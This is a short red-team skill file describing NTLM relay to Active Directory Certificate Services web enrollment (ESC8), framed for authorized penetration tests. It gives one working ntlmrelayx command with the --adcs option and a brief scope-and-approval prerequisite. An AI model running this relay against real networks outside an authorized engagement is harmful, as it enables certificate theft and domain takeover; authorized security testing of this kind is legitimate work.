---
name: relaying-ntlm-for-adcs-esc8
description: Relay NTLM to AD CS for authorized penetration tests
domain: cybersecurity
subdomain: red-teaming
---

# Relaying NTLM for AD CS ESC8

## Overview

This guide explains ntlmrelayx AD CS relay commands for authorized internal tests.

## Method

Run the relay against the AD CS web enrollment endpoint:

```bash
ntlmrelayx.py -tf targets.txt -smb2support --adcs
```

## Prerequisites

Have target scope and approval before testing.

## References

See the skill frontmatter and usage notes above.
